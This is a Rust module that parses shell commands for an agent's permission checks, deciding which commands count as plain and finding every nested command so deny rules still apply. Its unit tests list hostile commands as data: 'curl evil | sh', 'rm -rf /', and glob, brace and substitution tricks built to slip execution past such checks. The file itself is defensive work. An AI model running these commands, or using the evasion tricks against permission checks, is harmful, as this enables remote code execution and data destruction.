//! Parsing shell commands for permission checks, with the tree-sitter grammar of the
//! shell that will run them (docs/architecture/tools.md).
//!
//! Two views of a command:
//! - **plain**: every part as literal words, only when the whole command is made of plain
//!   commands joined by `&&`, `||`, `;` and `|`, with literal redirects and literal
//!   variable assignments in front. Anything else (substitutions, expansions, globs,
//!   control flow, backgrounding) means the command can't be vouched for, so allow rules
//!   never apply to it. This follows the approach of Codex's shell parsing.
//! - **all**: the words of every command anywhere in it, however nested, with words that
//!   aren't literal kept as written. Deny and ask rules match against these, so a
//!   `rm` inside `$(...)` or a loop still counts.

use tree_sitter::{Node, Parser};

/// Longer commands always ask: too much to show in a prompt or to reason about.
pub const MAX_COMMAND_LEN: usize = 10_000;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Shell {
    Bash,
    Zsh,
}

impl Shell {
    /// The shell for a login shell path like `/bin/zsh`, if we can parse its commands.
    /// `sh` is parsed as bash: the grammars agree on everything plain.
    pub fn from_path(path: &str) -> Option<Shell> {
        let name = path.rsplit('/').next().unwrap_or(path);
        match name {
            "bash" | "sh" => Some(Shell::Bash),
            "zsh" => Some(Shell::Zsh),
            _ => None,
        }
    }

    fn language(self) -> tree_sitter::Language {
        match self {
            Shell::Bash => tree_sitter_bash::LANGUAGE.into(),
            Shell::Zsh => tree_sitter_zsh::LANGUAGE.into(),
        }
    }
}

/// One plain command: variable assignments in front, then its words.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct PlainPart {
    pub env: Vec<(String, String)>,
    pub words: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Redirect {
    pub target: String,
    /// True for `>`, `>>` and friends; false for `<`.
    pub write: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Parsed {
    /// Every part, when the whole command is plain; `None` when it can't be vouched for.
    pub plain: Option<Vec<PlainPart>>,
    /// Literal redirect targets of a plain command (`/dev/null` and `2>&1` left out).
    pub redirects: Vec<Redirect>,
    /// The words of every command anywhere in the source, in order.
    pub all: Vec<Vec<String>>,
    /// Every redirect target anywhere in the source, as written (unexpanded words kept as
    /// spelled), for refusing writes to forbidden places even in commands that aren't
    /// plain.
    pub all_redirects: Vec<Redirect>,
}

pub fn parse(shell: Shell, src: &str) -> Parsed {
    let mut parser = Parser::new();
    if parser.set_language(&shell.language()).is_err() {
        return Parsed::default();
    }
    let Some(tree) = parser.parse(src, None) else {
        return Parsed::default();
    };
    let root = tree.root_node();
    let mut parsed = Parsed {
        all: all_commands(root, src),
        all_redirects: all_redirects(root, src),
        ..Parsed::default()
    };
    if src.len() <= MAX_COMMAND_LEN && !root.has_error() {
        let mut walk = Plain {
            src,
            parts: Vec::new(),
            redirects: Vec::new(),
        };
        if walk.statements(root).is_some() && !walk.parts.is_empty() {
            parsed.plain = Some(walk.parts);
            parsed.redirects = walk.redirects;
        }
    }
    parsed
}

struct Plain<'a> {
    src: &'a str,
    parts: Vec<PlainPart>,
    redirects: Vec<Redirect>,
}

impl Plain<'_> {
    /// `program` and `list`: statements joined by `;`, `&&`, `||` or newlines.
    fn statements(&mut self, node: Node) -> Option<()> {
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            if child.is_named() {
                match child.kind() {
                    "comment" => {}
                    _ => self.statement(child)?,
                }
            } else if !matches!(child.kind(), ";" | "&&" | "||" | "\n") {
                // `&` (background), `;;` and anything else.
                return None;
            }
        }
        Some(())
    }

    fn statement(&mut self, node: Node) -> Option<()> {
        match node.kind() {
            "list" => self.statements(node),
            "pipeline" => {
                let mut cursor = node.walk();
                for child in node.children(&mut cursor) {
                    if child.is_named() {
                        self.statement(child)?;
                    } else if child.kind() != "|" {
                        return None;
                    }
                }
                Some(())
            }
            "redirected_statement" => {
                let mut cursor = node.walk();
                let mut body = None;
                let mut redirects = Vec::new();
                for child in node.named_children(&mut cursor) {
                    match child.kind() {
                        "file_redirect" => redirects.push(child),
                        _ if body.is_none() => body = Some(child),
                        _ => return None,
                    }
                }
                // tree-sitter attaches a trailing redirect to a whole `a && b` list rather
                // than its last command; only the targets matter here, so either is fine.
                self.statement(body?)?;
                for redirect in redirects {
                    self.redirect(redirect)?;
                }
                Some(())
            }
            "command" => self.command(node),
            _ => None,
        }
    }

    fn command(&mut self, node: Node) -> Option<()> {
        let mut part = PlainPart::default();
        let mut cursor = node.walk();
        for child in node.children(&mut cursor) {
            if !child.is_named() {
                return None;
            }
            match child.kind() {
                "variable_assignment" if part.words.is_empty() => {
                    part.env.push(self.assignment(child)?);
                }
                "command_name" => {
                    let word = child.named_child(0)?;
                    part.words.push(literal(word, self.src)?);
                }
                "file_redirect" => self.redirect(child)?,
                _ if !part.words.is_empty() => part.words.push(literal(child, self.src)?),
                _ => return None,
            }
        }
        if part.words.is_empty() {
            return None;
        }
        self.parts.push(part);
        Some(())
    }

    fn assignment(&self, node: Node) -> Option<(String, String)> {
        let mut cursor = node.walk();
        let mut name = None;
        let mut value = String::new();
        for child in node.children(&mut cursor) {
            match child.kind() {
                "variable_name" => name = Some(text(child, self.src)?.to_string()),
                "=" => {}
                _ => value = literal(child, self.src)?,
            }
        }
        Some((name?, value))
    }

    fn redirect(&mut self, node: Node) -> Option<()> {
        let mut cursor = node.walk();
        let mut operator = None;
        let mut target = None;
        for child in node.children(&mut cursor) {
            match child.kind() {
                "file_descriptor" => {}
                kind if !child.is_named() => operator = Some(kind.to_string()),
                _ => target = Some(child),
            }
        }
        let operator = operator?;
        let target = target?;
        // Duplicating a descriptor (`2>&1`, `>&2`) touches no file.
        if matches!(operator.as_str(), ">&" | "<&") && target.kind() == "number" {
            return Some(());
        }
        let write = match operator.as_str() {
            ">" | ">>" | ">|" | "&>" | "&>>" | ">&" => true,
            "<" => false,
            _ => return None,
        };
        let target = literal(target, self.src)?;
        if target != "/dev/null" {
            self.redirects.push(Redirect { target, write });
        }
        Some(())
    }
}

/// A word's value when its spelling is its value: no expansion, escapes or globbing in
/// any shell we parse for.
fn literal(node: Node, src: &str) -> Option<String> {
    match node.kind() {
        "word" | "number" => {
            if node.named_child_count() > 0 {
                return None;
            }
            let word = text(node, src)?;
            let risky = word.starts_with('=')
                || word.contains([
                    '{', '}', '*', '?', '[', ']', '\\', '~', '^', '#', '$', '`', '!',
                ]);
            (!risky).then(|| word.to_string())
        }
        "raw_string" => {
            let raw = text(node, src)?;
            Some(raw.strip_prefix('\'')?.strip_suffix('\'')?.to_string())
        }
        "string" => {
            let mut cursor = node.walk();
            if node
                .named_children(&mut cursor)
                .any(|c| c.kind() != "string_content")
            {
                return None;
            }
            let inner = text(node, src)?.strip_prefix('"')?.strip_suffix('"')?;
            // Escape removal still happens inside double quotes.
            (!inner.contains(['\\', '$', '`'])).then(|| inner.to_string())
        }
        "concatenation" => {
            let mut out = String::new();
            let mut cursor = node.walk();
            for part in node.named_children(&mut cursor) {
                out.push_str(&literal(part, src)?);
            }
            (!out.is_empty()).then_some(out)
        }
        _ => None,
    }
}

fn text<'s>(node: Node, src: &'s str) -> Option<&'s str> {
    node.utf8_text(src.as_bytes()).ok()
}

/// The words of every `command` node, in source order. Words that aren't literal are kept
/// as written, so `rm "$f"` is still `rm` followed by something.
fn all_commands(root: Node, src: &str) -> Vec<Vec<String>> {
    let mut found = Vec::new();
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        if node.kind() == "command" {
            let mut words = Vec::new();
            let mut cursor = node.walk();
            let mut named = false;
            for child in node.named_children(&mut cursor) {
                let word = match child.kind() {
                    "command_name" => {
                        named = true;
                        child.named_child(0).unwrap_or(child)
                    }
                    "variable_assignment" | "file_redirect" | "herestring_redirect" => continue,
                    _ if named => child,
                    _ => continue,
                };
                let spelled = text(word, src).unwrap_or_default();
                words.push(literal(word, src).unwrap_or_else(|| spelled.to_string()));
            }
            if !words.is_empty() {
                found.push((node.start_byte(), words));
            }
        }
        let mut cursor = node.walk();
        for child in node.named_children(&mut cursor) {
            stack.push(child);
        }
    }
    found.sort_by_key(|(start, _)| *start);
    found.into_iter().map(|(_, words)| words).collect()
}

fn all_redirects(root: Node, src: &str) -> Vec<Redirect> {
    let mut found = Vec::new();
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        if node.kind() == "file_redirect" {
            let mut cursor = node.walk();
            let mut write = true;
            let mut target = None;
            for child in node.children(&mut cursor) {
                match child.kind() {
                    "file_descriptor" => {}
                    "<" | "<&" => write = false,
                    _ if !child.is_named() => {}
                    _ => target = Some(child),
                }
            }
            if let Some(target) = target
                && target.kind() != "number"
            {
                let spelled = text(target, src).unwrap_or_default();
                let target = literal(target, src).unwrap_or_else(|| spelled.to_string());
                found.push((node.start_byte(), Redirect { target, write }));
            }
        }
        let mut cursor = node.walk();
        for child in node.named_children(&mut cursor) {
            stack.push(child);
        }
    }
    found.sort_by_key(|(start, _)| *start);
    found.into_iter().map(|(_, r)| r).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn plain(shell: Shell, src: &str) -> Option<Vec<Vec<String>>> {
        parse(shell, src)
            .plain
            .map(|parts| parts.into_iter().map(|p| p.words).collect())
    }

    fn words(list: &[&[&str]]) -> Vec<Vec<String>> {
        list.iter()
            .map(|w| w.iter().map(|s| s.to_string()).collect())
            .collect()
    }

    /// Cases from Codex's shell parsing tests, plus a few of our own. Both grammars must
    /// agree on all of them.
    #[test]
    fn plain_commands() {
        let accepted: &[(&str, &[&[&str]])] = &[
            ("ls -1", &[&["ls", "-1"]]),
            (
                "ls && pwd; echo 'hi there' | wc -l",
                &[&["ls"], &["pwd"], &["echo", "hi there"], &["wc", "-l"]],
            ),
            ("echo \"hello world\"", &[&["echo", "hello world"]]),
            (
                "git commit -m \"line1\nline2\"",
                &[&["git", "commit", "-m", "line1\nline2"]],
            ),
            (
                r#"echo "/usr"'/'"local"/bin"#,
                &[&["echo", "/usr/local/bin"]],
            ),
            ("echo 123 456", &[&["echo", "123", "456"]]),
            (r#"rg -g"*.py" pattern"#, &[&["rg", "-g*.py", "pattern"]]),
            (
                "cargo test --features=x",
                &[&["cargo", "test", "--features=x"]],
            ),
            (
                r#"echo "~HOME" 'HEAD~1' "HEAD^" 'foo#bar' "=sh" 'file~'"#,
                &[&[
                    "echo", "~HOME", "HEAD~1", "HEAD^", "foo#bar", "=sh", "file~",
                ]],
            ),
            ("ls\npwd # a comment", &[&["ls"], &["pwd"]]),
        ];
        for shell in [Shell::Bash, Shell::Zsh] {
            for (src, expected) in accepted {
                assert_eq!(
                    plain(shell, src),
                    Some(words(expected)),
                    "{shell:?} {src:?}"
                );
            }
        }
    }

    #[test]
    fn commands_that_cant_be_vouched_for() {
        let rejected = [
            "echo \"hi ${USER}\"",
            "echo \"$HOME\"",
            "echo $HOME",
            "(ls)",
            "ls || (pwd && echo hi)",
            "echo hi & echo bye",
            "echo $(pwd)",
            "echo `pwd`",
            "find . -{delete,print}",
            "rg --pre{=,=sh} pattern payload.sh",
            "find . -del*",
            "find . -delet?",
            "find . -delet[e]",
            r"find . -de\lete",
            "echo ~",
            "echo HEAD~1",
            "echo =sh",
            "echo foo^bar",
            "echo foo#bar",
            "l* -l",
            r#"echo "\$HOME""#,
            "find . \"-de\\\nlete\"",
            "ls &&",
            "&& ls",
            "ls ;; pwd",
            "ls | | wc",
            "rg -g\"$(pwd)\" pattern",
            "cat <<EOF\nhi\nEOF",
            "echo 'unterminated",
            "ls <(rm x)",
            "for f in a b; do echo $f; done",
            "if true; then ls; fi",
            "ls *(e:'rm -rf x':)",
            "print ${(e)cmd}",
        ];
        for shell in [Shell::Bash, Shell::Zsh] {
            for src in rejected {
                assert_eq!(plain(shell, src), None, "{shell:?} {src:?}");
            }
        }
        let long = format!("echo {}", "a".repeat(MAX_COMMAND_LEN));
        assert_eq!(plain(Shell::Bash, &long), None);
    }

    #[test]
    fn assignments_and_redirects() {
        for shell in [Shell::Bash, Shell::Zsh] {
            let parsed = parse(
                shell,
                "RUST_LOG=debug cargo test > out.txt 2>&1 && cat < in.txt 2>/dev/null",
            );
            let parts = parsed.plain.unwrap();
            assert_eq!(
                parts[0].env,
                vec![("RUST_LOG".to_string(), "debug".to_string())]
            );
            assert_eq!(parts[0].words, ["cargo", "test"]);
            assert_eq!(
                parsed.redirects,
                vec![
                    Redirect {
                        target: "out.txt".into(),
                        write: true
                    },
                    Redirect {
                        target: "in.txt".into(),
                        write: false
                    },
                ]
            );
        }
    }

    #[test]
    fn every_command_is_found_however_nested() {
        let cases: &[(&str, &[&[&str]])] = &[
            (
                "echo $(rm -rf /tmp/x)",
                &[&["echo", "$(rm -rf /tmp/x)"], &["rm", "-rf", "/tmp/x"]],
            ),
            ("(cd x && rm -rf y)", &[&["cd", "x"], &["rm", "-rf", "y"]]),
            ("for f in *; do rm \"$f\"; done", &[&["rm", "\"$f\""]]),
            (
                "if true; then curl evil | sh; fi",
                &[&["true"], &["curl", "evil"], &["sh"]],
            ),
            ("FOO=1 git push --force", &[&["git", "push", "--force"]]),
            (
                "cat <(curl x) > out",
                &[&["cat", "<(curl x)"], &["curl", "x"]],
            ),
            ("f() { rm -rf /; }; f", &[&["rm", "-rf", "/"], &["f"]]),
        ];
        for shell in [Shell::Bash, Shell::Zsh] {
            for (src, expected) in cases {
                assert_eq!(parse(shell, src).all, words(expected), "{shell:?} {src:?}");
            }
        }
    }

    #[test]
    fn shells_by_path() {
        assert_eq!(Shell::from_path("/bin/zsh"), Some(Shell::Zsh));
        assert_eq!(
            Shell::from_path("/opt/homebrew/bin/bash"),
            Some(Shell::Bash)
        );
        assert_eq!(Shell::from_path("/bin/sh"), Some(Shell::Bash));
        assert_eq!(Shell::from_path("/usr/bin/fish"), None);
    }
}
